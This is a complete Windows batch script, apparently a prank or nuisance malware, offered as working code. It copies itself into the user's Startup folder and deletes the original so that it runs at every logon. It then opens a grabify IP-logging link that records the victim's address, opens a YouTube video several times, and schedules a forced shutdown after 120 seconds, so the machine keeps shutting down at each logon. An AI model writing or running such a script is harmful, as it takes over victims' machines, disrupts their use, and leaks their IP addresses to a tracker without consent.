@echo off
setlocal enabledelayedexpansion

rem Target startup folder
set "startup=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"

rem Full path to this batch file
set "src=%~f0"

rem Destination path
set "dest=%startup%\%~n0%~x0"

rem If already in startup folder, do nothing
if /I "%src%"=="%dest%" goto :done

rem Create startup folder if missing
if not exist "%startup%" mkdir "%startup%"

rem Copy self to startup folder
copy /Y "%src%" "%dest%" >nul

rem If copy succeeded, remove original
if exist "%dest%" del /Q "%src%"

:done
endlocal

start color 2 ftype
start "" "https://grabify.link/HFYQFU"
start "" "https://www.youtube.com/watch?v=jcj7UtRUo6E"
start "" "https://www.youtube.com/watch?v=jcj7UtRUo6E"
start "" "https://www.youtube.com/watch?v=jcj7UtRUo6E"
start "" "https://www.youtube.com/watch?v=jcj7UtRUo6E"

msg * "Distraction"
shutdown /s /t 120 /c "Discombobulate"